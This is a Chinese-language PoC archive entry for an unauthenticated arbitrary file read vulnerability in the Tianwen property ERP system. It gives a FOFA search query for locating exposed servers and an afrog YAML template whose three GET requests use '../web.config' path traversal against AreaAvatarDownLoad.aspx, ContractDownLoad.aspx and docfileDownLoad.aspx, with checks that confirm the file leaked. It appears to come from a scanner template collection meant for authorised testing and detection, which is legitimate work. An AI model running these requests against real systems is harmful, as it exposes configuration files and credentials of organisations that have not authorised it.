---
title: 'tianwen-erp-areaavatardownload-fileread: 天问物业ERP系统AreaAvatarDownLoad.aspx任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 天问
product: 天问物业ERP系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tianwen-erp-areaavatardownload-fileread.yaml
biupoc_url: https://poc.biu.life/ti/B_g65bm2n4zl3khFf8zsSpHdpgyBPy-MThx4yV_iJhnYOE6-3SmGKF_ls41o500pHEK9ZSff7WcsvUqWPEFmxqtAoZaVXKK10aJxoBfbNxSfvKuq6_v02QwB5I5_kX2jLp58X5QCXQao1Imp5Z2lLdnDwQlzKb5IQ4sc32PKKwWHWg
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FAreaAvatarDownLoad.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2440726
- https://github.com/ibaiw/2024Hvv/blob/main/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9A%20ERP%20%E7%B3%BB%E7%BB%9F%20AreaAvatarDownLoad.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- http://www.wwlib.cn/index.php/artread/artid/18303.html
- https://www.ddpoc.com/DVB-2024-6361.html
- https://www.secevery.com/toBugInfo?id=1815267493351170049
- https://cn-sec.com/archives/2984652.html
- https://ddpoc.com/DVB-2024-7579.html
- https://cn-sec.com/archives/3038516.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tianwen/tianwen-erp-lfi.yaml
---

# tianwen-erp-areaavatardownload-fileread: 天问物业ERP系统AreaAvatarDownLoad.aspx任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B_g65bm2n4zl3khFf8zsSpHdpgyBPy-MThx4yV_iJhnYOE6-3SmGKF_ls41o500pHEK9ZSff7WcsvUqWPEFmxqtAoZaVXKK10aJxoBfbNxSfvKuq6_v02QwB5I5_kX2jLp58X5QCXQao1Imp5Z2lLdnDwQlzKb5IQ4sc32PKKwWHWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：天问物业ERP系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

天问物业ERP系统/HM/M_Main/InformationManage/AreaAvatarDownLoad.aspx接口处存在任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。fofa：body="天问物业ERP系统" || body="国家版权局软著登字第1205328号" || body="/HM/M_Main/frame/sso.aspx"

## PoC

```yaml
id: tianwen-erp-areaavatardownload-fileread

info:
  name: 天问物业ERP系统AreaAvatarDownLoad.aspx任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    天问物业ERP系统/HM/M_Main/InformationManage/AreaAvatarDownLoad.aspx接口处存在任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。
    fofa：body="天问物业ERP系统" || body="国家版权局软著登字第1205328号" || body="/HM/M_Main/frame/sso.aspx"
  reference:
    - https://github.com/zeroChen00/exp-poc/blob/main/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FAreaAvatarDownLoad.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  created: 2025/03/13

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /HM/M_Main/InformationManage/AreaAvatarDownLoad.aspx?AreaAvatar=../web.config
    expression: |
      response.status == 200 && 
      response.headers["content-disposition"].contains("web.config") &&
      response.body.bcontains(b'<configuration>')&&
      response.body.bcontains(b'PublicKeyToken=b77a5c561934e089')

  r1:
    request:
      method: GET
      path: /HM/M_Main/InformationManage/ContractDownLoad.aspx?ContractFile=../web.config
    expression: |
      response.status == 200 && 
      response.headers["content-disposition"].contains("web.config") &&
      response.body.bcontains(b'<configuration>')&&
      response.body.bcontains(b'PublicKeyToken=b77a5c561934e089')
  r2:
    request:
      method: GET
      path: /HM/M_Main/WorkGeneral/docfileDownLoad.aspx?AdjunctFile=../web.config
    expression: |
      response.status == 200 && 
      response.headers["content-disposition"].contains("web.config") &&
      response.body.bcontains(b'<configuration>')&&
      response.body.bcontains(b'PublicKeyToken=b77a5c561934e089')

expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_tianwen-erp-areaavatardownload-fileread-天问物业erp系统areaavatardownload-aspx任意文件读取漏洞.yaml`](../../pocs/2025/2025_tianwen-erp-areaavatardownload-fileread-天问物业erp系统areaavatardownload-aspx任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tianwen-erp-areaavatardownload-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FAreaAvatarDownLoad.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2440726
- https://github.com/ibaiw/2024Hvv/blob/main/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9A%20ERP%20%E7%B3%BB%E7%BB%9F%20AreaAvatarDownLoad.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- http://www.wwlib.cn/index.php/artread/artid/18303.html
- https://www.ddpoc.com/DVB-2024-6361.html
- https://www.secevery.com/toBugInfo?id=1815267493351170049
- https://cn-sec.com/archives/2984652.html
- https://ddpoc.com/DVB-2024-7579.html
- https://cn-sec.com/archives/3038516.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tianwen/tianwen-erp-lfi.yaml
